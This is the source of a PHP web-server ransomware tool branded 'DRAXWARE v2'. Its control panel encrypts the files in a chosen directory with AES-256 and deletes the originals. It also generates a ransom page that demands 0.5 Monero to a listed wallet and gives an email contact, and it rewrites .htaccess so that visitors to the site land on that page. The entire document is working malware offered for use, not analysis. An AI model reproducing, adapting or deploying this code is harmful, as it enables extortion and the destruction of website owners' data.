<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>ENCRYPTOR v2</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Orbitron:wght@700&family=VT323&display=swap');
        * { box-sizing: border-box; }
        html, body { height: 100%; margin: 0; padding: 0; overflow: hidden; background:#000; color:#0f0; font-family:'VT323',monospace; }
        canvas#matrix { position:fixed; top:0; left:0; width:100%; height:100%; z-index:-1; opacity:0.15; }
        .main-container { display:flex; flex-direction:column; height:100vh; padding:10px; }
        .header { text-align:center; padding:10px 0; flex-shrink:0; }
        h1 { font-family:'Orbitron',sans-serif; color:#0f0; text-shadow:0 0 15px #0f0; font-size:clamp(1.8rem,5vw,2.8rem); margin:0; animation:blink 1.5s infinite; }
        @keyframes blink { 50% { opacity:0.6; } }
        .content { flex:1; overflow-y:auto; padding:10px; margin:0 auto; width:100%; max-width:650px; }
        .card { border:2px solid #0f0; border-radius:12px; background:rgba(0,10,0,0.95); padding:20px; box-shadow:0 0 25px #0f0,inset 0 0 10px #0f0; }
        .form-label { color:#0f0; font-size:1.1rem; text-shadow:0 0 5px #0f0; margin-bottom:6px; }
        .form-control,.form-select,textarea { background:#000; border:1px solid #0f0; color:#0f0; font-family:'VT323',monospace; font-size:1rem; box-shadow:0 0 8px #0f0; padding:8px; }
        .form-control::placeholder,textarea::placeholder { color:#060; }
        .btn { font-family:'Orbitron',sans-serif; font-size:1rem; padding:10px 16px; margin:8px 0; border:2px solid #0f0; background:#000; color:#0f0; box-shadow:0 0 12px #0f0; transition:all .3s; width:100%; }
        .btn:hover { background:#0f0; color:#000; box-shadow:0 0 20px #0f0,0 0 35px #0f0; }
        .btn-gen { background:#200; border-color:#f00; color:#f00; box-shadow:0 0 18px #f00; }
        .btn-gen:hover { background:#f00; color:#000; }
        .scrollable { max-height:180px; overflow-y:auto; border:1px dashed #0f0; padding:8px; background:rgba(17,17,17,.8); margin:12px 0; border-radius:5px; font-size:.9rem; backdrop-filter:blur(2px); }
        .form-check-input { filter:hue-rotate(90deg); }
        .form-check-label { color:#0f0; font-size:.95rem; }
        .alert { font-family:'VT323',monospace; font-size:1rem; text-align:center; margin:10px 0; padding:10px; border-radius:6px; width:100%; }
        .alert-success { background:rgba(0,50,0,.8); border:1px solid #0f0; color:#0f0; }
        .alert-danger { background:rgba(50,0,0,.8); border:1px solid #f00; color:#f00; }
        .modal-content { background:#000; border:2px solid #0f0; color:#0f0; font-family:'VT323',monospace; box-shadow:0 0 30px #0f0; }
        .modal-header,.modal-footer { border-color:#0f0; }
        .modal-title { font-family:'Orbitron',sans-serif; text-shadow:0 0 10px #0f0; }
        .btn-modal { background:#000; border:2px solid #0f0; color:#0f0; font-family:'Orbitron',sans-serif; }
        .btn-modal:hover { background:#0f0; color:#000; }
        @media (max-width:480px){ .card{padding:15px;} .form-control,.form-select,textarea{font-size:.9rem;} .btn{font-size:.9rem;padding:8px;} }
    </style>
</head>
<body>
<canvas id="matrix"></canvas>
<div class="main-container">
    <div class="header"><h1>DRAXWARE v2</h1></div>
    <div class="content">
        <div class="card">
            <!-- GENERATE DECRYPTOR + .HTACCESS -->
            <form method="post" class="mb-3">
                <button type="submit" name="generate_decryptor" class="btn btn-gen">GENERATE DECRYPTOR + .HTACCESS</button>
            </form>
            <!-- MAIN FORM -->
            <form method="post">
                <div class="mb-3">
                    <label class="form-label">KEY (32 CHARS)</label>
                    <input type="text" class="form-control" name="key" maxlength="32"
                           value="<?php echo htmlspecialchars($_POST['key'] ?? ''); ?>" placeholder="ENTER KEY" required>
                </div>
                <div class="mb-3">
                    <label class="form-label">ACTION</label>
                    <select class="form-select" name="action" onchange="this.form.submit()">
                        <option value="">SELECT</option>
                        <option value="encrypt" <?php echo ($_POST['action'] ?? '') === 'encrypt' ? 'selected' : ''; ?>>ENCRYPT</option>
                        <option value="decrypt" <?php echo ($_POST['action'] ?? '') === 'decrypt' ? 'selected' : ''; ?>>DECRYPT</option>
                    </select>
                </div>
                <div class="mb-3">
                    <label class="form-label">DIRECTORY</label>
                    <input type="text" class="form-control" name="target_dir"
                           value="<?php echo htmlspecialchars($_POST['target_dir'] ?? __DIR__); ?>" required>
                </div>
                <div class="mb-3">
                    <label class="form-label">MAX FILES</label>
                    <select class="form-select" name="file_limit" onchange="this.form.submit()">
                        <option value="10" <?php echo ($_POST['file_limit'] ?? '10') === '10' ? 'selected' : ''; ?>>10</option>
                        <option value="50" <?php echo ($_POST['file_limit'] ?? '') === '50' ? 'selected' : ''; ?>>50</option>
                        <option value="100" <?php echo ($_POST['file_limit'] ?? '') === '100' ? 'selected' : ''; ?>>100</option>
                        <option value="1000" <?php echo ($_POST['file_limit'] ?? '') === '1000' ? 'selected' : ''; ?>>1000</option>
                        <option value="all" <?php echo ($_POST['file_limit'] ?? '') === 'all' ? 'selected' : ''; ?>>ALL</option>
                    </select>
                </div>
                <div class="mb-3">
                    <label class="form-label">EXCLUDE (ONE PER LINE)</label>
                    <textarea class="form-control" name="exclude" rows="2" placeholder="config.php&#10;logs/"><?php echo htmlspecialchars($_POST['exclude'] ?? ''); ?></textarea>
                </div>
                <button type="submit" name="show_files" class="btn mb-2">SHOW FILES</button>
                <?php
                if (isset($_POST['show_files'])) {
                    $dir = realpath($_POST['target_dir']);
                    if (!$dir || !is_dir($dir)) {
                        echo '<div class="alert alert-danger">INVALID PATH</div>';
                    } else {
                        $action = $_POST['action'];
                        $extensions = $action === 'encrypt' ? ['txt','docx','jpg','pdf','csv','xlsx'] : ['enc'];
                        $files = findFilesInDir($dir, $extensions, $action);
                        $exclude = array_filter(preg_split('/\R/', $_POST['exclude'] ?? ''));
                        if (!empty($exclude)) {
                            $files = array_filter($files, function($f) use ($exclude) {
                                foreach ($exclude as $ex) {
                                    if (stripos($f, trim($ex)) !== false) return false;
                                }
                                return true;
                            });
                        }
                        $limit = $_POST['file_limit'] === 'all' ? count($files) : (int)$_POST['file_limit'];
                        $files = array_slice($files, 0, $limit);
                        echo '<p style="color:#0f0;"><strong>FOUND: ' . count($files) . '</strong></p>';
                        if (empty($files)) {
                            echo '<p class="text-muted">NO FILES</p>';
                        } else {
                            echo '<div class="scrollable"><div class="form-check">';
                            echo '<input class="form-check-input" type="checkbox" id="select-all" onclick="toggleSelectAll(this)">';
                            echo '<label class="form-check-label" for="select-all">SELECT ALL</label><br>';
                            foreach ($files as $f) {
                                $rel = substr($f, strlen($dir) + 1);
                                $id = md5($f);
                                $checked = in_array($f, $_POST['selected_files'] ?? []) ? 'checked' : '';
                                echo "<div class='form-check'>
                                        <input class='form-check-input' type='checkbox' name='selected_files[]' value='" . htmlspecialchars($f) . "' id='$id' $checked>
                                        <label class='form-check-label' for='$id'>" . htmlspecialchars($rel) . "</label>
                                      </div>";
                            }
                            echo '</div></div>';
                            echo '<button type="submit" name="process" class="btn btn-success">EXECUTE</button>';
                        }
                    }
                }
                ?>
            </form>
        </div>
    </div>
</div>

<!-- SUCCESS MODAL -->
<div class="modal fade" id="successModal" tabindex="-1">
    <div class="modal-dialog modal-dialog-centered">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title">DECRYPTOR + .HTACCESS READY</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <div class="modal-body">
                <p><strong>decryptor.php</strong> and <strong>.htaccess</strong> have been generated.</p>
                <p>Now visiting your site root will show the <strong>decryptor</strong> page.</p>
            </div>
            <div class="modal-footer">
                <button type="button" class="btn btn-modal" onclick="copyLink()">COPY DECRYPTOR LINK</button>
                <a href="/" class="btn btn-modal">VISIT SITE ROOT</a>
            </div>
        </div>
    </div>
</div>

<script>
const canvas = document.getElementById('matrix');
const ctx = canvas.getContext('2d');
let width, height;
function resize(){ width=canvas.width=window.innerWidth; height=canvas.height=window.innerHeight; }
resize(); window.addEventListener('resize',resize);
const letters='01アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン';
const fontSize=14; let columns=Math.floor(width/fontSize); const drops=Array(columns).fill(1);
function draw(){
    ctx.fillStyle='rgba(0,0,0,0.05)'; ctx.fillRect(0,0,width,height);
    ctx.fillStyle='#0f0'; ctx.font=fontSize+'px monospace';
    for(let i=0;i<drops.length;i++){
        const text=letters.charAt(Math.floor(Math.random()*letters.length));
        ctx.fillText(text,i*fontSize,drops[i]*fontSize);
        if(drops[i]*fontSize>height && Math.random()>0.975) drops[i]=0;
        drops[i]++;
    }
} setInterval(draw,35);
function toggleSelectAll(src){ document.querySelectorAll('input[name="selected_files[]"]').forEach(cb=>cb.checked=src.checked); }
function copyLink(){
    const link = window.location.origin + '/decryptor.php';
    navigator.clipboard.writeText(link).then(()=>{alert('Decryptor link copied!');});
}
</script>
<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>

<?php
/* ==================== GENERATE DECRYPTOR + .HTACCESS ==================== */
if (isset($_POST['generate_decryptor'])) {
    // Generate decryptor.php with loading animation
    $decryptor = <<<PHP
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>DECRYPTOR</title>
<link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
<style>
@import url('https://fonts.googleapis.com/css2?family=Orbitron:wght@700&family=VT323&display=swap');
*{box-sizing:border-box;}html,body{height:100%;margin:0;padding:0;overflow:hidden;background:#000;color:#0f0;font-family:'VT323',monospace;}
canvas{position:fixed;top:0;left:0;width:100%;height:100%;z-index:-1;opacity:0.1;}
.main{display:flex;flex-direction:column;height:100vh;padding:10px;}
.header{text-align:center;padding:10px 0;}
h1{font-family:'Orbitron',sans-serif;color:#0f0;text-shadow:0 0 10px #0f0;font-size:clamp(1.8rem,5vw,2.5rem);margin:0;animation:blink 1s infinite;}
@keyframes blink{50%{opacity:0.3;}}
.content{flex:1;overflow-y:auto;padding:10px;max-width:600px;margin:0 auto;}
.card{border:2px solid #0f0;padding:25px;border-radius:10px;background:rgba(0,15,0,0.8);box-shadow:0 0 20px #0f0,inset 0 0 10px #0f0;}
.ransom{background:#111;border:1px dashed #0f0;padding:15px;margin:20px 0;color:#0f0;font-size:1rem;text-align:left;border-radius:5px;}
.key-input{background:#000;border:1px solid #0f0;color:#0f0;font-size:1.1rem;text-align:center;letter-spacing:1px;padding:10px;}
.key-input::placeholder{color:#060;}
.btn-decrypt{background:#000;border:2px solid #0f0;color:#0f0;font-family:'Orbitron',sans-serif;font-size:1.1rem;padding:12px 30px;margin-top:15px;transition:all .3s;box-shadow:0 0 15px #0f0;width:100%;}
.btn-decrypt:hover{background:#0f0;color:#000;box-shadow:0 0 25px #0f0;}
.status{margin-top:15px;font-size:1rem;min-height:25px;}
.contact{margin-top:20px;font-size:0.9rem;color:#0a0;text-align:center;}
.progress-bar{background:#0f0;animation:pulse 1.5s infinite;display:inline-block;width:10px;height:10px;border-radius:50%;margin-left:5px;}
@keyframes pulse{0%,100%{opacity:1;}50%{opacity:0.5;}}

/* LOADING OVERLAY */
#loadingOverlay{
    position:fixed;top:0;left:0;width:100%;height:100%;
    background:rgba(0,0,0,0.92);z-index:9999;
    display:flex;flex-direction:column;justify-content:center;align-items:center;
    color:#0f0;font-family:'VT323',monospace;
}
#loadingOverlay .spinner{
    width:60px;height:60px;border:6px solid #0f0;border-top-color:transparent;
    border-radius:50%;animation:spin 1s linear infinite;margin-bottom:20px;
}
@keyframes spin{to{transform:rotate(360deg);}}
#loadingOverlay .msg{font-size:1.3rem;text-shadow:0 0 8px #0f0;}
</style>
</head>
<body>
<canvas id="matrix"></canvas>

<div id="loadingOverlay" style="display:none;">
    <div class="spinner"></div>
    <div class="msg">DECRYPTING .enc FILES…</div>
</div>

<div class="main">
<div class="header"><h1 class="blink">YOUR FILES ARE ENCRYPTED</h1></div>
<div class="content">
<div class="card">
<div class="ransom">
<strong>TO DECRYPT, PAY:</strong><br><code>0.5 XMR (Monero)</code><br><br>
<strong>WALLET:</strong><br>
<code id="wallet">88rYLZ3d5f2uN1v8L3kPqW9xM7nT2jF5hG8sK9pL4mN6oP7qR8sT9uV</code>
<button onclick="copyWallet()" class="btn btn-sm btn-dark float-end">Copy</button><br><br>
<em>Send exactly 0.5 XMR. After payment, contact us for key.</em>
</div>
<div class="contact"><strong>Contact:</strong> <code>drac0h3x@proton.me</code></div>
<form method="post" id="decrypt-form">
<input type="text" class="form-control key-input" name="key" maxlength="32" placeholder="ENTER 32-CHAR KEY" required autofocus>
<button type="submit" name="decrypt_all" class="btn-decrypt">DECRYPT ALL .enc FILES (FULL SERVER)</button>
</form>
<div class="status" id="status">
<?php
if (isset(\$_POST['self_destruct'])) {
    @unlink(__FILE__);
    exit;
}
if (isset(\$_POST['decrypt_all'])) {
    \$key = \$_POST['key'];
    if (strlen(\$key) !== 32) {
        echo "<span style='color:#f00;'>KEY MUST BE 32 CHARS!</span>";
        echo "<script>document.getElementById('loadingOverlay').style.display='none';</script>";
    } else {
        echo "<div style='color:#0f0;'>Scanning all readable directories... <span class='progress-bar'></span></div>";
        flush(); ob_flush();
        \$decrypted = 0;
        \$root = (DIRECTORY_SEPARATOR === '/') ? '/' : (stripos(PHP_OS,'WIN')===0 ? 'C:\\\\' : '/');
        \$iterator = new RecursiveIteratorIterator(
            new class(\$root) extends RecursiveFilterIterator {
                private \$root;
                public function __construct(\$root){
                    \$this->root = \$root;
                    parent::__construct(new RecursiveDirectoryIterator(\$root, RecursiveDirectoryIterator::SKIP_DOTS));
                }
                public function accept(){
                    \$cur = \$this->current();
                    return \$cur->isReadable() && \$cur->isDir();
                }
                public function getChildren(){
                    return new static(\$this->current()->getPathname());
                }
            },
            RecursiveIteratorIterator::SELF_FIRST
        );
        foreach (\$iterator as \$dir) {
            try {
                \$files = new DirectoryIterator(\$dir->getPathname());
                foreach (\$files as \$file) {
                    if (\$file->isFile() && strtolower(\$file->getExtension())==='enc' && \$file->isReadable()) {
                        \$path = \$file->getPathname();
                        \$data = @file_get_contents(\$path);
                        if (\$data===false) continue;
                        \$iv = substr(hash('sha256',\$key),0,16);
                        \$dec = openssl_decrypt(\$data,'aes-256-cbc',\$key,OPENSSL_RAW_DATA,\$iv);
                        if (\$dec!==false) {
                            \$orig = preg_replace('/\.enc\$/i','',\$path);
                            if (@file_put_contents(\$orig,\$dec)) {
                                @unlink(\$path);
                                \$decrypted++;
                            }
                        }
                    }
                }
            } catch (Exception \$e) { /* skip */ }
        }
        if (\$decrypted>0) {
            echo "<div style='color:#0f0; margin-top:15px;'><strong>SUCCESS:</strong> \$decrypted .enc files decrypted!</div>";
            echo "<div style='color:#0f0; margin-top:10px;' id='cleanup-msg'>Cleaning up decryptor in 3 seconds...</div>";
            echo "<script>
                document.getElementById('loadingOverlay').style.display='none';
                setTimeout(function(){
                    fetch('',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'self_destruct=1'})
                    .then(()=>{document.getElementById('cleanup-msg').innerHTML='Decryptor removed. Redirecting...';setTimeout(()=>{window.location='index.php';},800);})
                    .catch(()=>{setTimeout(()=>{window.location='index.php';},800);});
                },3000);
            </script>";
        } else {
            echo "<div style='color:#f00;'>FAILED: Wrong key or no readable .enc files.</div>";
            echo "<script>document.getElementById('loadingOverlay').style.display='none';</script>";
        }
    }
}
?>
</div>
</div>
</div>
</div>

<script>
const canvas=document.getElementById('matrix');const ctx=canvas.getContext('2d');
let w=canvas.width=window.innerWidth; let h=canvas.height=window.innerHeight;
window.addEventListener('resize',()=>{w=canvas.width=window.innerWidth;h=canvas.height=window.innerHeight;});
const letters='01アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン';
const fontSize=14; let cols=Math.floor(w/fontSize); const drops=Array(cols).fill(1);
function draw(){
    ctx.fillStyle='rgba(0,0,0,0.05)';ctx.fillRect(0,0,w,h);ctx.fillStyle='#0f0';ctx.font=fontSize+'px monospace';
    for(let i=0;i<drops.length;i++){
        const text=letters.charAt(Math.floor(Math.random()*letters.length));
        ctx.fillText(text,i*fontSize,drops[i]*fontSize);
        if(drops[i]*fontSize>h && Math.random()>0.975) drops[i]=0;
        drops[i]++;
    }
}setInterval(draw,35);

document.getElementById('decrypt-form').addEventListener('submit', function(){
    document.getElementById('loadingOverlay').style.display = 'flex';
});

function copyWallet(){
    navigator.clipboard.writeText(document.getElementById('wallet').innerText).then(()=>{alert('Wallet copied!');});
}
</script>
</body>
</html>
PHP;

    // Generate .htaccess
    $htaccess = "DirectoryIndex decryptor.php\n";

    $success = true;
    if (!file_put_contents('decryptor.php', $decryptor)) {
        $success = false;
        echo '<div class="alert alert-danger">FAILED TO WRITE decryptor.php</div>';
    }
    if (!file_put_contents('.htaccess', $htaccess)) {
        $success = false;
        echo '<div class="alert alert-danger">FAILED TO WRITE . .htaccess (check permissions)</div>';
    }

    if ($success) {
        echo '<script>var modal=new bootstrap.Modal(document.getElementById("successModal"));modal.show();</script>';
    }
}

/* ==================== ENCRYPT / DECRYPT SELECTED ==================== */
if (isset($_POST['process'])) {
    $key = $_POST['key'];
    if (strlen($key) !== 32) {
        echo '<script>alert("KEY MUST BE 32 CHARS!")</script>';
    } else {
        $selected = $_POST['selected_files'] ?? [];
        foreach ($selected as $file) {
            if (!file_exists($file)) continue;
            $_POST['action'] === 'encrypt' ? encryptFile($file, $key) : decryptFile($file, $key);
        }
        echo '<script>alert("' . count($selected) . ' FILES PROCESSED!")</script>';
    }
}

function findFilesInDir($dir, $extensions, $action) {
    $files = [];
    try {
        foreach (new RecursiveIteratorIterator(new RecursiveDirectoryIterator($dir, RecursiveDirectoryIterator::SKIP_DOTS)) as $file) {
            if ($file->isFile()) {
                $ext = strtolower($file->getExtension());
                if ($action === 'encrypt' && !in_array($ext, $extensions) && $ext !== 'enc') {
                    $files[] = $file->getPathname();
                } elseif ($action === 'decrypt' && $ext === 'enc') {
                    $files[] = $file->getPathname();
                }
            }
        }
    } catch (Exception $e) {}
    return $files;
}

function encryptFile($file, $key) {
    $data = file_get_contents($file);
    $iv = substr(hash('sha256', $key), 0, 16);
    $enc = openssl_encrypt($data, 'aes-256-cbc', $key, OPENSSL_RAW_DATA, $iv);
    file_put_contents($file . '.enc', $enc);
    unlink($file);
}

function decryptFile($file, $key) {
    $data = file_get_contents($file);
    $iv = substr(hash('sha256', $key), 0, 16);
    $dec = openssl_decrypt($data, 'aes-256-cbc', $key, OPENSSL_RAW_DATA, $iv);
    if ($dec !== false) {
        file_put_contents(str_replace('.enc', '', $file), $dec);
        unlink($file);
    }
}
?>
</body>
</html>
